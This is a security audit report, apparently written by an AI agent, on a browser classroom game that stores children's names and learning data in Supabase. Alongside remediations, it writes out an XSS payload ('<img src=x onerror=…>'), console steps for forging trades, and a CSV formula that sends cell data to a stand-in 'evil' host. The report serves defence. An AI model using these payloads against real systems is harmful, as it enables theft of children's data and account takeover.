# Security Audit Report

**Date**: 2026-12-04
**Scope**: full
**Engine**: none configured (`engine.name` unset in `project.yaml`; `technical-preferences.md` says "TO BE CONFIGURED"). The game is a single-file HTML5/JavaScript web app (`index.html`) using supabase-js 2.45.4.
**Audited by**: security-engineer (spawned by the coordinating session, following `/security-audit`)
**Files scanned**: 1 source file (`index.html`, 9,448 lines, partial manual review: see Coverage), 1 config file (`online-config.js`). Ignored by instruction: `.claude/`, `docs/`.
**Multiplayer scope**: `platform.multiplayer` / `platform.online` are unset in `project.yaml`. The game has online features (Supabase Realtime rooms, trading, friend battles, class dashboard), so it is rated as **multiplayer**: every HIGH counts as CRITICAL for the release recommendation. Record this with `/project-settings platform.multiplayer=true` and `platform.online=true`.

---

## Executive Summary

| Severity | Count | Must Fix Before Release |
|----------|-------|------------------------|
| CRITICAL | 2 | Yes, all |
| HIGH | 6 (count as CRITICAL: multiplayer) | Yes, all |
| MEDIUM | 6 | Recommended |
| LOW | 3 | Optional |

**Release recommendation**: **DO NOT SHIP** (open CRITICAL findings; open HIGH findings also count as CRITICAL because the game is multiplayer).

The most serious problems are on the **class dashboard**, which stores children's first names and their learning results:
1. Anyone who knows a class code (every pupil in the class does) can write any data into the class's rows. The dashboard renders that data without escaping, so an attacker can run script in the teacher's browser (SEC-001).
2. The teacher PIN has a 4-character minimum and there is no rate limit or lockout, so it can be brute-forced online to read the whole class's data (SEC-002).

Trading and friend battles are fully client-authoritative and can be forged (SEC-006, SEC-007). Save codes have no integrity check, and they can carry an XSS payload (SEC-009, SEC-010).

### Coverage and NOT ASSESSED items

- **Engine pattern sets (Categories 1 to 3)**: `engine.name` is unset, so under the skill's rule **the grep pattern sets for Categories 1, 2 and 3 are NOT ASSESSED**. The Godot, Unity and Unreal lists do not apply to a browser JS game. A manual JavaScript review was done instead, and its findings are reported below. Those categories are **not** called passed or verified safe.
- **Deployed Supabase server state: NOT ASSESSED.** The server could not be seen. The intended schema is embedded in `index.html:9052-9089` (`DASH_SQL`), and the findings rate that script. The teacher must confirm the live project matches it (see "Required server-side controls").
- **Supabase Realtime authorization: NOT ASSESSED** server-side. The client uses public broadcast/presence channels (`index.html:8753`), with no private-channel flag.
- **Full innerHTML sink sweep: NOT ASSESSED / partial.** This review covered the online, trade, battle-message, dashboard, profile, save-code, settings and Cup code paths, plus `toast`, `dialogue`, `battleMsg` and `showModal`. Not covered: the remaining ~8,000 lines of rendering code, including `fmtQ()` (custom question text, `index.html:1868`) and the battle engine beyond `pvpOnMsg`.
- **Category 6 CVE lookup: NOT ASSESSED.** No CVE database was queried for supabase-js 2.45.4.
- `workflow` tier: not set in `project.yaml`, so whether the Polish to Release gate requires this report could not be determined.

---

## CRITICAL Findings

### SEC-001: Stored XSS in the teacher dashboard via unescaped pupil progress data
**Category**: Input / Data
**File**: `index.html` lines 9206, 9209, 9204 (`chip`), 9191 (`topicScore`), 9217, 9219-9220; server side 9066-9074 (`ww_report`)
**Description**: The dashboard escapes `x.name` and `x.pupil`, but inserts the values from the pupil-supplied `data` jsonb straight into `innerHTML`. The unescaped values are `d.dex`, `d.badges`, `d.hsBadges`, `d.topLv`, `d.total`, `d.asked`, `t.n`, and `t.recent` (returned as-is by `topicScore`, then used in chip text and in a `style="width:…"` attribute). `ww_report` accepts any jsonb up to 20 KB and does not validate its shape.
**Attack scenario**: A pupil, or anyone who learns the class code, calls `ww_report` directly with the public key and sends `p_data = {"dex":"<img src=x onerror=…>"}`. The payload runs when the teacher opens the dashboard. It can read `DASH.pin` and `DASH.code` (`index.html:9180`), download every pupil's row, delete pupils with `ww_remove_pupil`, and read all profiles in localStorage on the teacher's device.
**Remediation**:
(1) Coerce every numeric field before rendering, e.g. `const num = v => Number.isFinite(+v) ? Math.round(+v) : 0`, and pass all remote text through `esc()`.
(2) Validate the data server-side in `ww_report`: check `jsonb_typeof` for each key, only allow known keys, and clamp the ranges. Do the same for `p_name`, e.g. allow only letters, spaces and hyphens.
(3) Add a Content-Security-Policy (see SEC-015).
**Sweep recommended**: audit every other `innerHTML` that renders data from a remote peer, an imported save code or the dashboard for the same "numbers are assumed safe" pattern (SEC-009 is a second instance).
**Effort**: Low

### SEC-002: Teacher PIN can be brute-forced online, exposing children's names and learning data
**Category**: Network / Data
**File**: `index.html` lines 9062, 9064, 9075-9080, 9084, 9151, 9172
**Description**: The PIN only needs 4 characters (`length(p_pin) < 4`). Nothing limits or locks out repeated tries on `ww_create_class`, `ww_dashboard` or `ww_remove_pupil`, and all three are granted to `anon`. `ww_create_class` returns true or false for a given code and PIN, so it works as a PIN-checking oracle. `gen_salt('bf')` uses the default cost of 6, which is cheap per attempt. Class codes are short, chosen by the teacher (e.g. `3HEND`), and known to every pupil. `ww_report` returning false also reveals whether a code exists (line 9069).
**Attack scenario**: A pupil, or an outsider who guesses a code, scripts about 10,000 RPC calls to find a numeric 4-digit PIN. That gives them every pupil's first name, their weakest topics, their accuracy and their last-played dates. This is a data breach of children's data, and the attacker can also delete pupils.
**Remediation**:
- Require a stronger secret: at least 8 characters, or a server-generated random code.
- Add attempt throttling in the database. For example, keep a `ww_attempts` table keyed by code and lock out for 15 minutes after 5 failures. Also turn on Supabase's API rate limiting or put the RPCs behind an Edge Function.
- Return the same response whether the code or the PIN is wrong.
- Better still, replace the PIN with Supabase Auth for teachers (magic link to a school email) and RLS that limits each class row to its `auth.uid()` owner.
**Effort**: Medium

---

## HIGH Findings
(The game is multiplayer, so each of these counts as CRITICAL for the release recommendation.)

### SEC-003: Class codes go to whoever claims them first (class squatting / takeover)
**Category**: Network
**File**: `index.html` lines 9063-9064, 9154
**Description**: `ww_create_class` inserts the code with the caller's PIN `on conflict do nothing`. The first person to open a code becomes its owner. Teachers are never authenticated.
**Attack scenario**: Someone pre-claims likely codes (class names, room numbers, a code they overheard). Pupils who later type that code join the attacker's class, so the attacker receives their names and progress. The real teacher just sees "That PIN doesn't match" and picks another code, but pupils may already have joined the squatted one.
**Remediation**: Generate class codes on the server: random, 8 or more characters from an unambiguous alphabet. Return the code only to an authenticated teacher. Do not let clients choose codes.
**Effort**: Medium

### SEC-004: Anyone with a class code can write or forge rows in the class (no server authority on progress)
**Category**: Network / Cheat
**File**: `index.html` lines 9066-9074, 9121-9123
**Description**: `ww_report` trusts the client's `p_pupil`, `p_name` and `p_data`. There is no per-class row cap, no rate limit and no check that the caller is the pupil. `pupilId` is generated client-side with `Math.random` (line 9121).
**Attack scenario**: A pupil floods the class with hundreds of fake pupils, or with offensive names that the teacher sees and may project on screen. They can also inflate their own results. If they learn another pupil's `pupilId` (for example from a shared device), they can overwrite that pupil's record. The teacher's assessment data becomes untrustworthy.
**Remediation**:
- Cap rows per class, e.g. 40.
- Rate-limit by IP or code.
- Validate `p_name` against an allowlist pattern.
- Issue the pupil ID from the server (returned by `ww_report` on first join) and store a token hash, so a row can only be updated by its holder.
- Tell teachers on the dashboard that the data is self-reported.
**Effort**: Medium

### SEC-005: Unprotected "Teacher settings" let a pupil redirect online traffic and capture the teacher PIN
**Category**: Data / Network
**File**: `index.html` lines 6685 (button on the title screen, no gate), 7079-7105, 9044-9045, 7124-7128, 9177, 9185
**Description**: Any pupil can open Teacher settings. From there they can change the Supabase URL and key for the device, change the device's class code, read the device's progress, and delete other players. The dashboard sends the teacher's code and PIN to whatever project is configured.
**Attack scenario**: On a shared classroom device, a pupil sets `sbUrl` to their own Supabase project. When the teacher next opens the dashboard on that device, the PIN goes to the pupil's project, and so do every other pupil's progress reports from that device. The pupil can then use the PIN against the real project.
**Remediation**:
- Put a grown-up gate on Teacher settings: a teacher passcode stored as a hash in localStorage, or at least a non-trivial challenge.
- Make `online-config.js` authoritative. Ignore per-device `sbUrl`/`sbKey` overrides when the config file is present, or show the active project host very prominently next to the PIN field.
- Only allow URLs matching `^https://[a-z0-9]+\.supabase\.co$`.
**Effort**: Low

### SEC-006: Trades are client-authoritative, so creatures (legendaries, shinies, max level) can be forged
**Category**: Cheat / Network
**File**: `index.html` lines 8806-8807, 8855-8856, 8882-8899
**Description**: `sanitizeOffer` only checks that the species exists and clamps exp/xp. Nothing proves the sender owns the creature, and the sender's client decides whether to remove it. Commit is not atomic: each side commits as soon as it receives the peer's `tready`. Messages are not signed, and `from`/`pid` are self-asserted (SEC-008).
**Attack scenario**: In the browser console, a pupil sends `toffer` with `{id:"everwyrm", shiny:true, exp:<max>}` and then `tready`, never giving anything up. They can mint legendary creatures for the whole class, or take a real creature from a classmate. A malicious client that sends `tready` and then drops the connection leaves the trade one-sided.
**Remediation**: Real anti-cheat needs a server-side inventory, which this design does not have. Proportionate options:
(a) Move trades to an Edge Function or RPC that holds both inventories server-side. This is High effort.
(b) Accept that trades are cosmetic. Clamp what can be received (no legendary or mythic species through trade, and a received creature's level no higher than your own top level), and document it as an accepted risk.
At minimum, do (b) and get the teacher's sign-off.
**Effort**: Low for (b), High for (a)

### SEC-009: XSS through imported save codes and imported progress
**Category**: Save / Input
**File**: `index.html` lines 9395 (`${d.s.coins || 0}` in the code preview), 6339 (`save.coins` in the top bar), 7071-7072 (`t.n` and `h` from imported progress), 9416-9417 (import without validation)
**Description**: `decodeSave` only checks `v === 2` and that `s` is an object. Numeric fields are then rendered without escaping. The preview (line 9395) runs the payload as soon as a pupil presses "Check code", before importing. After import the payload is stored in localStorage and runs on every load.
**Attack scenario**: A pupil shares "my save code with every legendary" on the class page. The code contains `coins:"<img src=x onerror=…>"`. Every device that pastes it runs the script. The script can read all profiles and settings on that device and can hook the dashboard PIN field on a teacher device.
**Remediation**: Validate and rebuild imported saves against a schema: an allowlist of keys, numbers coerced and clamped, species IDs checked against `SPECIES`, and strings length-limited and escaped. Run imports through `migrateSave` plus a new `sanitizeSave()` before any rendering. Apply the same sanitiser to `store.get` results on load.
**Effort**: Medium

### SEC-010: Save codes have no integrity protection (progression bypass)
**Category**: Save / Cheat
**File**: `index.html` lines 9312-9333, 9412-9420, 5051-5070
**Description**: Save codes are base64 of deflated JSON with no checksum, signature or bounds checks. Coins, badges, the team, story flags and progress can all be edited freely, and so can localStorage. The edited values then flow into the dashboard (SEC-004) and into trades (SEC-006).
**Attack scenario**: A pupil decodes the code, sets `coins: 999999` and all badges, re-encodes it and loads it. The progression is bypassed and the teacher dashboard shows fake mastery.
**Remediation**: Any checksum made by the client can be forged by a client, because a browser game cannot keep a key secret. Proportionate fix:
- Run schema and bounds validation (SEC-009), with plausibility checks such as badges needing beaten leaders and dex count no higher than the team.
- Add a simple checksum so accidental corruption is detected.
- Treat dashboard numbers as self-reported.
For a non-competitive classroom game, offline progression tampering can be documented as an accepted risk once it can no longer cause XSS or reach other players.
**Effort**: Medium

---

## MEDIUM Findings

### SEC-007: Friend battles: the opponent's client reports its own hits and damage
**Category**: Cheat / Network
**File**: `index.html` lines 8935-8949, 8809, 8951-8954
**Description**: `bmove` carries `ok` (whether the answer was correct) and `dmg` (up to 200), and both are trusted. `bquit` is also trusted. Rewards (coins and exp) are applied locally.
**Attack scenario**: A console user always sends `ok:true, dmg:200` and wins every friend battle without answering questions. That undermines the educational point of the feature. Rewards are small (20 coins).
**Remediation**: Clamp `dmg` to the value computed locally from the known move and level (PVP_LV is fixed, so the receiver can compute damage itself), and send only `kind` and `ok`. Accept the remaining risk because answers cannot be verified without a server.
**Effort**: Low

### SEC-008: Realtime rooms are public broadcast channels with self-asserted identity
**Category**: Network
**File**: `index.html` lines 8739, 8752-8757, 8774, 8790, 8976-8988, 9033
**Description**: Anyone who has the public key and a 5-character room code (31^5, about 28.6M combinations, generated with `Math.random`) can join. `from`, `pid` and `name` are chosen by the client. Position packets (`p`) for any `pid` are accepted, so an attacker can move or rename another child's avatar. Request spam (`treq`/`breq`) is not rate-limited beyond the client's own 20 events per second. Names are free text and are shown to other children (line 8986, 14 characters).
**Attack scenario**: A stranger or classmate scripts joins to guessed or overheard codes. They see children's first names, harass them with requests, or impersonate a friend in order to trade.
**Remediation**:
- Use Supabase Realtime **private channels** (`config: { private: true }`) with RLS on `realtime.messages`, tied to authenticated sessions, e.g. anonymous sign-in plus class membership.
- Generate room codes with `crypto.getRandomValues` and make them longer.
- Ignore `p` packets whose `pid` does not match the presence key of the sending socket.
- Rate-limit incoming requests per peer on the client.
- Consider picking display names from a list (e.g. "Clever Koala") instead of free text in rooms.
**Effort**: Medium

### SEC-011: Child privacy: names and learning data are shared and stored without notice, consent, retention limits or self-deletion
**Category**: Data
**File**: `index.html` lines 9296-9298 (name input: "first name" is only a hint, 14 characters), 8740 and 8968 (name broadcast to the room), 9123 (name plus learning profile sent to Supabase), 9133, 9154, 9229-9234 (CSV export)
**Description**: The game sends a child-entered name, a persistent pupil ID, accuracy, weakest topics and play times to a third-party processor (Supabase). Gaps:
- Nothing stops a child entering a full name.
- There is no in-game privacy notice and no school or parent consent step.
- There is no retention period or automatic deletion; rows stay until the teacher removes them.
- A pupil cannot leave a class or delete their row.
- The data region is unknown.
Google Fonts (lines 7-9) also sends each child's IP address to Google on every load.
**Attack scenario / impact**: Compliance exposure for the school under the Australian Privacy Act (APPs) and state education department rules on cloud services for student data. The same applies under GDPR/UK-GDPR (Age Appropriate Design Code) or COPPA/FERPA if the game is used outside Australia. The data also widens the impact of SEC-002 and SEC-001.
**Remediation**:
- Add a short privacy notice for teachers and parents.
- Have the school approve use of the Supabase project and choose a data region (e.g. ap-southeast-2).
- Add a "Leave class and delete my data" button (an RPC that deletes the pupil's own row by token).
- Purge rows older than about 12 months with a pg_cron job.
- Strip surnames: warn if the name contains a space, or allow letters only.
- Self-host the fonts.
- Keep the data minimal; the current summary is reasonably minimal already.
**Effort**: Medium

### SEC-012: Classmate characters may use real pupils' names
**Category**: Data
**File**: `index.html` line 8636 onward (`const CLASS = [["Tanner Tornado", …], ["Zayn Zoomington", …], ["Enzo Engine-Noodle", …], ["Seth Spaghetti", …], …]`). The staff-like characters (Principal "Mr Mac", "Ms Shaw") may also be real.
**Description**: The Class Cup roster pairs first names with alliterative nicknames, which suggests they are based on real pupils in the author's class. The file is published (GitHub repo / Pages), so it ties real children's first names to the school and teacher context, alongside staff names. Whether these are real people could not be confirmed.
**Attack scenario / impact**: Children's names are disclosed publicly without parental consent, in a document that can identify the school. This may breach school or department policy on publishing student information.
**Remediation**: Confirm with the teacher. If any names are real, replace them with fictional names (or get written parental consent) and remove them from the git history (for example with `git filter-repo`), because earlier commits are public. Review staff names the same way.
**Effort**: Low

### SEC-013: CSV formula injection in the dashboard export
**Category**: Input
**File**: `index.html` lines 9230-9233
**Description**: `q()` quotes cells but does not neutralise a leading `=`, `+`, `-`, `@`, tab or carriage return. Pupil names are attacker-controlled (SEC-004).
**Attack scenario**: A forged pupil named `=HYPERLINK("https://evil/?"&A2,"x")`. When the teacher opens the CSV in Excel or Sheets, the formula runs and can leak data or lure clicks.
**Remediation**: Prefix such cells with `'`, e.g. `const safe = s => /^[=+\-@\t\r]/.test(s) ? "'" + s : s`.
**Effort**: Low

### SEC-014: supabase-js loaded from a CDN without Subresource Integrity
**Category**: Dependency
**File**: `index.html` lines 8730-8734
**Description**: The script is version-pinned (`@2.45.4`, which is good) but has no `integrity` or `crossorigin` attribute. A compromised CDN or package would run with access to the teacher PIN and all pupil data.
**Remediation**: Set `s.integrity = "sha384-…"` (the hash of that exact file) and `s.crossOrigin = "anonymous"`, or better, vendor the file next to `index.html`.
**Effort**: Low

---

## LOW Findings

### SEC-015: No Content-Security-Policy; `esc()` does not escape single quotes
**Category**: Input
**File**: `index.html` line 1335 (`esc`), `<head>` (no CSP meta tag)
**Description**: `esc()` covers `& < > "` but not `'`. No single-quoted attribute sink with user data was found in the code reviewed. There is no CSP to limit the damage from SEC-001 or SEC-009.
**Remediation**: Add `'` to `&#39;` in `esc()`. Add a CSP meta tag, e.g. `default-src 'self'; connect-src https://*.supabase.co wss://*.supabase.co; script-src 'self' 'unsafe-inline' https://cdn.jsdelivr.net; img-src 'self' data: blob:; font-src https://fonts.gstatic.com`. `'unsafe-inline'` is needed while the game is a single file; consider moving the script out of the file so it can be removed.
**Effort**: Low

### SEC-016: Identifiers come from `Math.random`
**Category**: Network
**File**: `index.html` lines 8739 (room codes), 8752 (peer ID), 9121 (pupil ID)
**Remediation**: Use `crypto.getRandomValues` or `crypto.randomUUID()`.
**Effort**: Low

### SEC-017: The teacher PIN stays in memory for the whole session and is re-sent on every refresh
**Category**: Data
**File**: `index.html` lines 9180, 9185, 9225
**Remediation**: Have the server issue a short-lived session token after the PIN check, or move to Supabase Auth (SEC-002). Clear `DASH` when the teacher leaves the dashboard.
**Effort**: Low

---

## Required server-side controls (deployed state NOT ASSESSED)

The deployed Supabase project could not be seen. These must be verified:
1. RLS is **enabled with no policies** on `ww_classes` and `ww_progress`, as in `DASH_SQL` lines 9056-9058. There must be no direct `select`/`insert` grants for `anon`.
2. There are no other tables in `public` with RLS off. Check with Supabase Security Advisor or `select relname from pg_class where relrowsecurity = false and relnamespace = 'public'::regnamespace;`.
3. Only the four `ww_*` functions are executable by `anon`, and they match `DASH_SQL`. The functions are `security definer` with `search_path` set, which is good. The live versions must not be older edits.
4. Brute-force throttling is added (SEC-002), along with a row cap and data validation in `ww_report` (SEC-001, SEC-004).
5. Realtime: "Allow public access" for channels is reviewed and private channels with `realtime.messages` RLS are enabled (SEC-008).
6. The service-role/secret key is never placed in `online-config.js` or `index.html`. Only the publishable key is present today, which is correct and by design.

---

## Accepted Risk

None recorded yet. Candidates for the teacher's decision: SEC-010 (offline progression tampering, once SEC-009 is fixed), and the remaining parts of SEC-006 and SEC-007 if trades and battles stay peer-to-peer and are clamped.

---

## Dependency Inventory

| Plugin / Library | Version | Source | Known CVEs |
|-----------------|---------|--------|------------|
| @supabase/supabase-js (UMD) | 2.45.4 (pinned) | cdn.jsdelivr.net, no SRI | NOT ASSESSED (no CVE lookup performed) |
| Google Fonts (Atkinson Hyperlegible, Baloo 2) | n/a | fonts.googleapis.com | n/a (privacy: sends pupils' IPs to Google) |
| Supabase (hosted backend) | n/a | supabase.co | n/a |

---

## Remediation Priority Order

1. SEC-001: Escape and coerce dashboard fields, and validate `ww_report` data server-side. Est. effort: Low
2. SEC-002: Stronger PIN or auth, plus throttling and lockout. Est. effort: Medium
3. SEC-005: Gate Teacher settings and lock the Supabase URL to the config file. Est. effort: Low
4. SEC-009: Sanitise imported save codes before rendering. Est. effort: Medium
5. SEC-003: Server-generated class codes. Est. effort: Medium
6. SEC-012: Confirm or replace real pupil and staff names, and purge them from git history. Est. effort: Low
7. SEC-004: Row cap, name validation and server-issued pupil token. Est. effort: Medium
8. SEC-011: Privacy notice, self-deletion, retention, self-hosted fonts. Est. effort: Medium
9. SEC-006: Clamp what trades can deliver, or decide on a server-side trade. Est. effort: Low / High
10. SEC-013, SEC-014, SEC-007, SEC-008, SEC-015, SEC-016, SEC-017: hardening. Est. effort: Low to Medium

---

## Re-Audit Trigger

Run `/security-audit` again after fixing any CRITICAL or HIGH findings, and complete the NOT ASSESSED items: the deployed Supabase configuration, the full innerHTML sweep including `fmtQ`, and the CVE lookup. Set `engine.name` (or record that this is a vanilla HTML5/JS project) and `platform.multiplayer` / `platform.online` so later audits do not run unconfigured. At `workflow: standard` and `full`, the Polish to Release gate requires this report with no open CRITICAL or HIGH items.
